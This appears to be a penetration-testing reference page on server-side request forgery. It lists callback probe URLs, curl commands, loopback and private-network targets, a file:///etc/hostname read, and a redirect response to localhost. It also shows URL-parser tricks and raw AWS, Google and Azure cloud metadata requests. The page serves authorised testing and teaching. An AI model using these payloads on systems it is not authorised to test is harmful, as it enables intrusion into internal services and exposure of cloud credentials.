---
title: SSRF
description: >-
  Server-side fetch probes covering callback confirmation, internal destinations, redirects, and cloud metadata request requirements.
icon: satellite-dish
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSRF

## SSRF — Fetch Contexts & Network Reachability

{% hint style="info" %}
**What is SSRF?**

Server-Side Request Forgery (SSRF) allows input to influence a server's outgoing requests. The reachable destinations and impact depend on the request method, allowed schemes, headers, redirect policy, and whether the response is returned. A callback proves a fetch occurred; it does not by itself prove access to internal services.
{% endhint %}

<details open>

<summary>Confirm a Server Fetch</summary>

Use a unique listener path for each request and record both DNS and HTTP events.

{% code title="Fetch an HTTPS marker endpoint" overflow="wrap" %}
```text
https://callback.example/ssrf/probe-01
```
{% endcode %}

{% code title="Compare plain HTTP" overflow="wrap" %}
```text
http://callback.example/ssrf/probe-02
```
{% endcode %}

Scheme differences can expose separate policies or client behaviour.

{% code title="Submit a URL parameter without manual encoding" overflow="wrap" %}
```bash
curl -G 'https://app.example/preview' --data-urlencode 'url=https://callback.example/ssrf/probe-03'
```
{% endcode %}

Adapt the route and field name to the actual application.

{% code title="Submit a JSON fetch request" overflow="wrap" %}
```bash
curl 'https://app.example/preview' -H 'Content-Type: application/json' --data '{"url":"https://callback.example/ssrf/probe-04"}'
```
{% endcode %}

</details>

<details open>

<summary>Loopback & Internal Services</summary>

These destinations refer to the server executing the request, which may be inside a container or separate worker.

{% code title="IPv4 loopback service" overflow="wrap" %}
```text
http://127.0.0.1:8080/health
```
{% endcode %}

{% code title="IPv6 loopback service" overflow="wrap" %}
```text
http://[::1]:8080/health
```
{% endcode %}

{% code title="Internal hostname and known route" overflow="wrap" %}
```text
http://service.internal.example:8080/health
```
{% endcode %}

{% code title="Private network address" overflow="wrap" %}
```text
http://10.0.0.10:8080/health
```
{% endcode %}

Use a known service address; timing alone cannot reliably identify an open port.

{% code title="File scheme capability check" overflow="wrap" %}
```text
file:///etc/hostname
```
{% endcode %}

Works only when the fetch library supports file URLs and policy permits local file access.

</details>

<details open>

<summary>Redirect & Parsing Boundaries</summary>

A URL can pass validation at one layer but resolve differently at the fetch layer. Capture the actual destination and inspect every redirect hop.

{% code title="Controlled redirect response" overflow="wrap" %}
```http
HTTP/1.1 302 Found
Location: http://127.0.0.1:8080/health
Content-Length: 0


```
{% endcode %}

Host this response on your controlled endpoint and submit that endpoint as the original URL.

{% code title="Userinfo before the actual host" overflow="wrap" %}
```text
https://allowed.example@callback.example/ssrf/probe-05
```
{% endcode %}

In standard URL parsing the host is callback.example; allowed.example is userinfo.

{% code title="Host-like text in a URL fragment" overflow="wrap" %}
```text
https://callback.example/ssrf/probe-06#allowed.example
```
{% endcode %}

The fragment is not sent in an HTTP request. It must not influence destination allowlisting.

</details>

<details open>

<summary>Cloud Metadata Request Shapes</summary>

Metadata protection is provider- and configuration-specific. The examples show required request shapes, not automatic credential access.

{% code title="AWS IMDSv2 token exchange" overflow="wrap" %}
```http
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 60
Content-Length: 0


```
{% endcode %}

The fetch primitive must support PUT and the custom header. [AWS IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html) then requires the returned token on metadata GET requests.

{% code title="AWS metadata GET with a token" overflow="wrap" %}
```http
GET /latest/meta-data/instance-id HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: TOKEN


```
{% endcode %}

TOKEN is the response from the token exchange. Simple URL-only SSRF may be unable to make either request.

{% code title="Google metadata request header" overflow="wrap" %}
```http
GET /computeMetadata/v1/instance/id HTTP/1.1
Host: metadata.google.internal
Metadata-Flavor: Google


```
{% endcode %}

Requires the Google metadata endpoint and header support.

{% code title="Azure instance metadata header" overflow="wrap" %}
```http
GET /metadata/instance?api-version=2021-02-01 HTTP/1.1
Host: 169.254.169.254
Metadata: true


```
{% endcode %}

Requires Azure's metadata endpoint and the Metadata header.

</details>

